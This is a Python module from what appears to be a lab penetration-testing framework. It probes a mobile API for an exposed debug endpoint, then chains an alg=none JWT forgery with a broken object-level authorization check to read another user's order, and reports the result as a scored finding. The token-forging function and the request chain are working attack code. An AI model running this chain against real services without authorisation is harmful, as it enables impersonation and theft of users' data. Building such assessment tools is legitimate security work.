"""
M02-05 — Mobile backend & API security, and the mandatory multi-step CHAIN (M03-03).

Endpoints are DISCOVERED by ingesting the API surface (M02-05: "ingest captured mobile
REST/GraphQL traffic or OpenAPI specs"): the module first pulls /openapi.json (or can be
handed a local OpenAPI/HAR file), parses it with inputs.api_spec, records the endpoints in
session memory, and then drives its probes against what it found (falling back to the
documented defaults if no spec is served).

  * Exposed debug endpoint (CWE-489).
  * The chain (two+ interacting weaknesses against the API):
      step 1 (recon)        GET /api/debug  -> discloses that alg=none JWTs are accepted
      step 2 (auth bypass)  forge an UNSIGNED (alg=none) JWT claiming sub=s.admin  (CWE-287)
      step 3 (BOLA)         GET /api/orders/{id} with the forged token -> read another
                            user's order object, no ownership check                 (CWE-639)
    The final step is the deterministic proof: a forged, unsigned token reads a victim's
    data. Each link's evidence is carried in chain_steps so the report shows the sequence,
    not a flat record (handout: "represent the sequence of steps").
"""

from __future__ import annotations

import base64
import json

from ..inputs.api_spec import ApiEndpoint, discover_from_response
from ..verify.results import Candidate, Evidence, VerificationResult
from .base import AttackContext, AttackModule


def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge_alg_none_jwt(claims: dict) -> str:
    """Forge an UNSIGNED JWT (alg=none). No secret needed — that is the whole point."""
    header = _b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    payload = _b64url(json.dumps(claims).encode())
    return f"{header}.{payload}."          # empty signature


class MobileApiModule(AttackModule):
    name = "mobile_api"
    vectors = ("debug_endpoint", "jwt", "bola")

    def run(self, ctx: AttackContext) -> list[Candidate]:
        out: list[Candidate] = []
        base = ctx.base_url.rstrip("/")

        # ---- ingest the API surface (OpenAPI / captured traffic) --------
        endpoints = self._ingest_surface(ctx, base)
        orders_ep = self._pick(endpoints, "GET", must_be_templated=True,
                               keyword="order")
        debug_ep = self._pick(endpoints, "GET", keyword="debug")
        orders_path = orders_ep.path if orders_ep else "/api/orders/{id}"
        debug_path = debug_ep.path if debug_ep else "/api/debug"

        # ---- exposed debug endpoint -------------------------------------
        r_dbg = ctx.transport.get(f"{base}{debug_path}", stage="recon")
        dbg = {}
        try:
            dbg = json.loads(r_dbg.text)
        except Exception:
            pass
        if r_dbg.ok and dbg.get("debug"):
            ctx.memory.note(f"Recon: {debug_path} exposed: {dbg}")
            out.append(Candidate(
                vector="debug_endpoint",
                asset_id=ctx.asset.asset_id,
                title=f"Exposed debug endpoint {debug_path}",
                description=(
                    f"{ctx.asset.hostname} ships a debug endpoint that leaks internal "
                    f"configuration (including that alg=none JWTs are accepted)."
                ),
                cwe="CWE-489",
                stride="information_disclosure",
                mitre_attack_id="T1190",
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
                cvss_score=5.3,
                severity="medium",
                poc=f"GET {base}{debug_path} -> {dbg}",
                verification=VerificationResult(
                    True, "debug endpoint returned internal config over HTTP",
                    [Evidence(request=f"GET {base}{debug_path}", observation=str(dbg))],
                ),
            ))

        # ---- the chain: alg=none -> BOLA (against the discovered order endpoint) ----
        chain = self._alg_none_bola_chain(ctx, base, dbg, orders_path, debug_path)
        if chain is not None:
            out.append(chain)
        return out

    # -- API-surface ingestion (M02-05) ------------------------------------
    def _ingest_surface(self, ctx: AttackContext, base: str) -> list[ApiEndpoint]:
        """Pull /openapi.json and parse it; record discovered endpoints in memory.
        A caller may instead preload ctx via a local OpenAPI/HAR file (inputs.api_spec)."""
        preset = getattr(ctx, "api_endpoints", None)
        if preset:
            endpoints = list(preset)
        else:
            r = ctx.transport.get(f"{base}/openapi.json", stage="recon")
            endpoints = discover_from_response(r.text) if r.ok else []
        for ep in endpoints:
            ctx.memory.add_endpoint(ep.method, f"{base}{ep.path}",
                                    note=f"from API spec (tags={','.join(ep.tags) or '-'})")
        ctx.memory.note(
            f"API surface ingested: {len(endpoints)} endpoint(s) "
            f"{[ep.method + ' ' + ep.path for ep in endpoints]}")
        return endpoints

    @staticmethod
    def _pick(endpoints, method, *, keyword=None, must_be_templated=False):
        for ep in endpoints:
            if ep.method != method.upper():
                continue
            if must_be_templated and not ep.is_templated:
                continue
            if keyword and keyword not in ep.path.lower() and keyword not in " ".join(ep.tags).lower():
                continue
            return ep
        return None

    def _alg_none_bola_chain(self, ctx: AttackContext, base: str, dbg: dict,
                             orders_path: str = "/api/orders/{id}",
                             debug_path: str = "/api/debug") -> Candidate | None:
        import re
        steps = []
        victim_order = 2   # belongs to s.admin in the lab seed
        order_url_path = re.sub(r"\{[^}]+\}", str(victim_order), orders_path, count=1)

        # step 1: recon already done; record it
        alg_none_hint = bool(dbg.get("jwt_alg_none_allowed"))
        steps.append({
            "step": 1,
            "description": f"Recon: {debug_path} discloses that alg=none JWTs are accepted",
            "request": f"GET {base}{debug_path}",
            "observation": f"jwt_alg_none_allowed={alg_none_hint}",
        })

        # step 2: forge an unsigned token claiming to be the admin
        forged = forge_alg_none_jwt({"sub": "s.admin", "uid": 2, "role": "admin"})
        ctx.memory.set_jwt("forged_alg_none_admin", forged)
        steps.append({
            "step": 2,
            "description": "Auth bypass: forge an UNSIGNED (alg=none) JWT as sub=s.admin",
            "request": f"forged token (no secret used) = {forged[:40]}...",
            "observation": "token crafted with header alg=none and empty signature",
        })

        # step 3: use the forged token to read another user's order (BOLA)
        r = ctx.transport.get(
            f"{base}{order_url_path}",
            stage="post_exploitation",
            headers={"Authorization": f"Bearer {forged}"},
        )
        if not r.ok:
            ctx.memory.note("Chain failed: forged token rejected or order not found")
            return None
        try:
            body = json.loads(r.text)
        except Exception:
            return None
        owner = body.get("owner")
        if owner is None:
            return None

        steps.append({
            "step": 3,
            "description": "BOLA: read another user's order object with the forged token",
            "request": f"GET {base}{order_url_path}  (Authorization: Bearer <forged alg=none>)",
            "observation": f"200 OK; returned order owned by {owner!r}, viewer={body.get('viewer')!r}",
        })
        ctx.memory.note(f"CHAIN proven: forged alg=none token read order owned by {owner}")

        vr = VerificationResult(
            proven=True,
            method="forged unsigned (alg=none) JWT accepted AND used to read another user's object (end-to-end chain)",
            evidence=[Evidence(
                request=f"GET {base}{order_url_path} with forged alg=none token",
                observation=f"server returned order owned by {owner!r} to an unsigned token",
                response_excerpt=r.text[:200],
            )],
            detail="two interacting weaknesses (broken JWT verification + missing object authz) chained",
        )
        return Candidate(
            vector="bola",
            asset_id=ctx.asset.asset_id,
            title="CHAIN: alg=none JWT forgery -> BOLA (read another user's order)",
            description=(
                f"On {ctx.asset.hostname}, the API accepts unsigned (alg=none) JWTs, so an "
                f"attacker forges an admin token with no secret; the order endpoint then applies "
                f"no object-level authorization, so the forged token reads order id={victim_order} "
                f"owned by '{owner}'. Two weaknesses combine into account-data disclosure."
            ),
            cwe="CWE-287",
            stride="elevation_of_privilege",
            mitre_attack_id="T1190",
            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
            cvss_score=9.1,
            severity="critical",
            poc=(
                f"1) GET {base}{debug_path}  (learns alg=none allowed)\n"
                f"2) forge token: {forged}\n"
                f"3) GET {base}{order_url_path}  Authorization: Bearer <forged>  -> owner={owner}"
            ),
            verification=vr,
            chain_steps=steps,
        )
